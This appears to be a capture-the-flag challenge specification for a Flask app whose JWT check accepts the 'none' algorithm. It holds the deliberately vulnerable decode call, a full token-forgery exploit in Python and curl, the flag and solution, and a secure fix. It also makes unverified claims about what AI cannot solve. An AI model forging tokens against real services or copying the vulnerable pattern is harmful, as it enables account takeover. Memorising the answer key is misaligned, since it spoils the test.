# Token Time Travel - Challenge Specification

## Technical Details

### Challenge Metadata
- **Name:** Token Time Travel
- **Category:** Web Security
- **Subcategory:** JWT Vulnerabilities / Authentication Bypass
- **Difficulty:** Intermediate
- **Estimated Solve Time:** 15-30 minutes for intermediate players, 30-60 minutes for beginners
- **Port:** 8088
- **Flag Format:** `42BCN{jwt_t1m3_tr4v3l_m4st3r_2024}`

### Technology Stack
- **Backend:** Python 3.11 + Flask 3.0.0
- **Frontend:** Vanilla JavaScript + HTML5 + CSS3
- **JWT Library:** PyJWT 2.8.0
- **Container:** Docker + Docker Compose
- **Dependencies:** Flask, Werkzeug, PyJWT

---

## Vulnerability Details

### CVE-Like Description
**CWE-347: Improper Verification of Cryptographic Signature**

The application accepts JWT tokens with the "none" algorithm, which bypasses signature verification. This allows attackers to forge tokens with arbitrary claims, including escalating privileges from regular user to administrator.

### Vulnerable Code
```python
# In app.py, line ~85
decoded = jwt.decode(
    token, 
    SECRET_KEY, 
    algorithms=["HS256", "HS512", "none"],  # VULNERABILITY: "none" algorithm
    options={
        "verify_signature": True,
        "verify_exp": True,
        "verify_nbf": True,
        "verify_iat": True
    }
)
```

The vulnerability exists because:
1. The `algorithms` parameter includes `"none"`
2. PyJWT allows unsigned tokens when "none" is in the allowed algorithms
3. No additional verification of the algorithm used in the token header
4. Claims like "role" and "username" are trusted after decoding

### Attack Vector
1. **Input:** HTTP request with Authorization header containing JWT token
2. **Processing:** Server decodes JWT and checks claims (role, username)
3. **Vulnerability:** Server accepts "none" algorithm tokens without signature
4. **Exploitation:** Attacker modifies token claims and removes signature
5. **Impact:** Privilege escalation from user to admin

### JWT Structure
```
header.payload.signature

Header (Base64URL encoded):
{
  "typ": "JWT",
  "alg": "HS256"  // or "none" for attack
}

Payload (Base64URL encoded):
{
  "username": "user",
  "role": "user",     // Change to "admin"
  "iat": 1234567890,
  "exp": 1234571490,
  "nbf": 1234567890
}

Signature (HMAC-SHA256):
HMACSHA256(base64UrlEncode(header) + "." + base64UrlEncode(payload), secret)
// Removed for "none" algorithm
```

---

## Learning Objectives

### Primary Concepts
1. **JWT Structure:** Understanding three-part token format (header.payload.signature)
2. **Algorithm Confusion:** How "none" algorithm bypasses security
3. **Privilege Escalation:** Modifying claims to gain unauthorized access
4. **Base64URL Encoding:** How to encode/decode JWT components

### Secondary Concepts
1. **Web Authentication:** Bearer token authentication pattern
2. **Cryptographic Signatures:** Why signatures are critical
3. **Security Misconfiguration:** Accepting dangerous algorithms
4. **Defense in Depth:** Why single-point security fails

---

## AI Resistance Features

### Why This Challenge Is Difficult for AI

#### 1. Requires Hands-On Manipulation
- Must actually modify base64-encoded data
- Need to construct valid base64url strings
- Can't solve through code reading alone
- Requires interaction with live server

**AI Challenge:** LLMs can't directly manipulate binary data or base64 strings in a live environment.

#### 2. Multi-Tool Workflow
- Need jwt.io or similar decoder
- Base64url encoder/decoder
- HTTP client (curl/browser)
- Understanding of multiple formats

**AI Challenge:** Coordinating multiple tools and formats exceeds typical AI chat capabilities.

#### 3. Context-Specific Vulnerability
- "none" algorithm attack is subtle
- Not all JWT libraries vulnerable the same way
- Requires specific PyJWT knowledge
- Version-dependent behavior

**AI Challenge:** Generic JWT knowledge insufficient; needs specific PyJWT 2.8.0 behavior.

#### 4. Trial-and-Error Process
- Must test token modifications
- Server provides specific error messages
- Need to iterate based on feedback
- Multiple validation checks to pass

**AI Challenge:** Can't perform trial-and-error against live server.

#### 5. Encoding Details Matter
- Base64url vs Base64 (- and _ instead of + and /)
- Padding requirements
- Trailing dot in "none" algorithm tokens
- JSON structure in decoded form

**AI Challenge:** Subtle encoding differences that LLMs often get wrong.

#### 6. No Direct Flag Access
- Flag not in source code initially
- Can't grep for flag
- Must successfully authenticate to retrieve
- Requires complete exploit chain

**AI Challenge:** Can't shortcut by finding flag in files.

---

## Expected Player Journey

### Phase 1: Discovery (5 minutes)
- Access web interface
- Read challenge description
- Login with username to get token
- Observe token format

### Phase 2: Token Inspection (5-10 minutes)
- Use /api/verify to decode token
- Visit jwt.io to understand structure
- Identify "role": "user" in payload
- Notice "alg": "HS256" in header

### Phase 3: Research (10-15 minutes)
- Google "JWT vulnerabilities"
- Learn about "none" algorithm attack
- Understand base64url encoding
- Research how to modify JWT tokens

### Phase 4: Token Modification (10-15 minutes)
- Decode header and payload from base64url
- Change "alg" to "none" in header
- Change "role" to "admin" in payload
- Change "username" to "admin" in payload
- Re-encode both parts
- Remove signature (keep trailing dot)

### Phase 5: Exploitation (5 minutes)
- Submit modified token to /api/admin
- Debug any encoding issues
- Receive flag upon success

### Total Estimated Time: 25-50 minutes

---

## Detailed Solution

### Step-by-Step Exploit

#### 1. Get Initial Token
```bash
curl -X POST http://localhost:8088/api/login \
  -H "Content-Type: application/json" \
  -d '{"username":"hacker"}'
```

Response:
```json
{
  "token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImhhY2tlciIsInJvbGUiOiJ1c2VyIiwiaWF0IjoxNjk4MDE...",
  "message": "Welcome hacker! Your token is valid for 1 hour."
}
```

#### 2. Decode Token
Visit jwt.io or use Python:

```python
import base64
import json

token = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImhhY2tlciIsInJvbGUiOiJ1c2VyIiwiaWF0IjoxNjk4MDE..."

# Split token
parts = token.split('.')
header_encoded = parts[0]
payload_encoded = parts[1]

# Decode header
header = json.loads(base64.urlsafe_b64decode(header_encoded + '=='))
print(header)  # {"alg": "HS256", "typ": "JWT"}

# Decode payload
payload = json.loads(base64.urlsafe_b64decode(payload_encoded + '=='))
print(payload)  # {"username": "hacker", "role": "user", ...}
```

#### 3. Modify Header and Payload
```python
# Modified header
new_header = {
    "alg": "none",  # Changed from HS256
    "typ": "JWT"
}

# Modified payload
new_payload = {
    "username": "admin",  # Changed from hacker
    "role": "admin",      # Changed from user
    "iat": payload["iat"],
    "exp": payload["exp"],
    "nbf": payload["nbf"]
}
```

#### 4. Encode New Token
```python
# Encode header
header_encoded = base64.urlsafe_b64encode(
    json.dumps(new_header, separators=(',', ':')).encode()
).rstrip(b'=').decode()

# Encode payload
payload_encoded = base64.urlsafe_b64encode(
    json.dumps(new_payload, separators=(',', ':')).encode()
).rstrip(b'=').decode()

# Create new token (no signature, but keep trailing dot)
new_token = f"{header_encoded}.{payload_encoded}."
print(new_token)
```

#### 5. Get Flag
```bash
curl -X GET http://localhost:8088/api/admin \
  -H "Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6ImFkbWluIiwicm9sZSI6ImFkbWluIiwiaWF0IjoxNjk4MDE..."
```

Response:
```json
{
  "flag": "42BCN{jwt_t1m3_tr4v3l_m4st3r_2024}",
  "message": "Congratulations! You've successfully time-traveled to admin access! 🎉",
  "username": "admin",
  "role": "admin"
}
```

---

## Validation Checks

The server performs these checks (all must pass):

1. ✅ Token must be present in Authorization header
2. ✅ Token must decode successfully
3. ✅ Token must not be expired (exp claim)
4. ✅ Token must be valid now (nbf claim)
5. ✅ Role must be "admin"
6. ✅ Username must be "admin"

---

## Scoring and Hints

### Hint System
6 progressive hints available through `/api/hint?level=1-6`:

1. JWT structure basics (what are header/payload/signature)
2. Identifying the role claim
3. Understanding algorithm weaknesses
4. The "none" algorithm vulnerability
5. Complete modification steps
6. Full solution with code

### Scoring Recommendations
- **No hints:** 100 points
- **Hints 1-2:** 90 points
- **Hints 3-4:** 75 points
- **Hint 5:** 60 points
- **Hint 6 (solution):** 40 points

---

## Testing and Validation

### Test Cases

#### Test 1: Normal User Token (Should Fail)
```bash
# Get user token
TOKEN=$(curl -s -X POST http://localhost:8088/api/login \
  -H "Content-Type: application/json" \
  -d '{"username":"test"}' | jq -r .token)

# Try admin access
curl -X GET http://localhost:8088/api/admin \
  -H "Authorization: Bearer $TOKEN"

# Expected: {"error": "Access denied. Admin role required."}
```

#### Test 2: Modified None Algorithm (Should Succeed)
```python
import base64, json

header = base64.urlsafe_b64encode(b'{"alg":"none","typ":"JWT"}').rstrip(b'=').decode()
payload = base64.urlsafe_b64encode(b'{"username":"admin","role":"admin","iat":1698011000,"exp":9999999999,"nbf":1698011000}').rstrip(b'=').decode()
token = f"{header}.{payload}."

# Use this token - should get flag
```

#### Test 3: Expired Token (Should Fail)
```python
# Create token with past expiration
payload = {
    "username": "admin",
    "role": "admin",
    "iat": 1000000000,
    "exp": 1000000001,  # Expired
    "nbf": 1000000000
}
# Expected: {"error": "Token expired"}
```

---

## Deployment Specifications

### Container Configuration
```yaml
Resources:
  - CPU: 0.5 cores
  - Memory: 256MB
  - Disk: 100MB
  - Network: Bridge mode

Security:
  - Read-only filesystem: No
  - Non-root user: Yes (ctfuser)
  - Network isolation: Optional
  - Resource limits: Recommended
```

### Environment Variables
```bash
FLASK_ENV=production
PYTHONUNBUFFERED=1
PORT=8088
```

### Health Check
```bash
curl -f http://localhost:8088/ || exit 1
```

---

## Security Considerations

### Intentional Vulnerabilities (For CTF)
1. ✅ Accepts "none" algorithm in JWT verification
2. ✅ No rate limiting on login/admin endpoints
3. ✅ Weak secret key (for educational purposes)
4. ✅ Detailed error messages (aid exploitation)

### Unintentional Vulnerabilities (Should Avoid)
- ❌ No actual system compromise possible
- ❌ Container isolated from host
- ❌ No sensitive data except CTF flag
- ❌ No persistent storage
- ❌ No network access to other services

### Production Remediation
```python
# SECURE VERSION - DO NOT USE IN CHALLENGE!
import jwt
from functools import wraps

ALLOWED_ALGORITHMS = ["HS256"]  # ONLY allow HS256
SECRET_KEY = "use-strong-random-key-from-env"

def verify_token(f):
    @wraps(f)
    def decorated(*args, **kwargs):
        token = request.headers.get('Authorization', '').replace('Bearer ', '')
        
        try:
            # Strict algorithm verification
            header = jwt.get_unverified_header(token)
            if header.get('alg') not in ALLOWED_ALGORITHMS:
                return jsonify({"error": "Invalid algorithm"}), 401
            
            # Decode with strict verification
            decoded = jwt.decode(
                token,
                SECRET_KEY,
                algorithms=ALLOWED_ALGORITHMS,  # No "none"!
                options={
                    "verify_signature": True,
                    "verify_exp": True,
                    "verify_nbf": True,
                    "verify_iat": True,
                    "require": ["exp", "iat", "nbf", "role", "username"]
                }
            )
            
            request.token_data = decoded
            return f(*args, **kwargs)
            
        except jwt.InvalidTokenError:
            return jsonify({"error": "Invalid token"}), 401
    
    return decorated

@app.route("/api/admin")
@verify_token
def admin():
    if request.token_data.get("role") != "admin":
        return jsonify({"error": "Forbidden"}), 403
    return jsonify({"flag": FLAG})
```

---

## Related Challenges

### Easier
- Cookie manipulation (base64 JSON)
- Session hijacking
- Basic authentication bypass

### Similar Difficulty
- JWT HMAC key confusion (RS256 to HS256)
- JWT weak secret brute force
- OAuth token manipulation

### Harder
- JWT kid (Key ID) injection
- JWK (JSON Web Key) injection
- JWKS spoofing attacks

---

## Educational Resources

### Recommended Reading
1. **JWT.io** - Official JWT introduction and debugger
2. **OWASP JWT Cheat Sheet** - Security best practices
3. **Auth0 JWT Handbook** - Comprehensive guide
4. **PortSwigger JWT Attacks** - Web Security Academy

### Practice Platforms
1. **HackTheBox** - JWT-based challenges
2. **TryHackMe** - Web authentication rooms
3. **PentesterLab** - JWT exercises
4. **DVWA** - Basic authentication bypass

### Key Takeaways
After completing this challenge, players should understand:
- JWT structure and encoding
- Why signature verification is critical
- The "none" algorithm vulnerability
- Base64URL encoding/decoding
- Proper JWT validation techniques
- Defense against token manipulation

---

## Common Mistakes and Debugging

### Issue 1: Base64 vs Base64URL
**Problem:** Using standard base64 instead of base64url
**Solution:** Use `-` and `_` instead of `+` and `/`, remove padding `=`

### Issue 2: Trailing Dot
**Problem:** Forgetting the trailing dot after payload
**Solution:** Token format is `header.payload.` (note the final dot)

### Issue 3: JSON Formatting
**Problem:** Spaces in JSON affect encoding
**Solution:** Use `separators=(',', ':')` for compact JSON

### Issue 4: Timestamp Claims
**Problem:** Using expired timestamps
**Solution:** Use far future `exp` or copy from original token

### Issue 5: Missing Username
**Problem:** Only changing role, not username
**Solution:** Both role AND username must be "admin"

---

## Changelog

### Version 1.0 (Initial Release)
- Created JWT manipulation challenge
- Implemented "none" algorithm vulnerability
- Added 6-tier hint system
- Created comprehensive documentation
- Tested with Docker deployment
- Added AI-resistance features

### Future Enhancements (Potential)
- Add JWT weak secret brute force variant
- Implement kid injection challenge
- Create RS256 to HS256 confusion variant
- Add JWK injection advanced level
- Multiple flags for different techniques

---

## Credits

**Challenge Author:** ALI Team  
**Inspiration:** CVE-2015-9235 (JWT none algorithm vulnerability)  
**Framework:** 42BCN CTF Platform  
**Testing:** CTF Community  

---

## References

1. [RFC 7519 - JSON Web Token (JWT)](https://tools.ietf.org/html/rfc7519)
2. [Critical vulnerabilities in JWT libraries](https://auth0.com/blog/critical-vulnerabilities-in-json-web-token-libraries/)
3. [OWASP JWT Security Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html)
4. [PyJWT Documentation](https://pyjwt.readthedocs.io/)

---

**Last Updated:** 2025-10-22
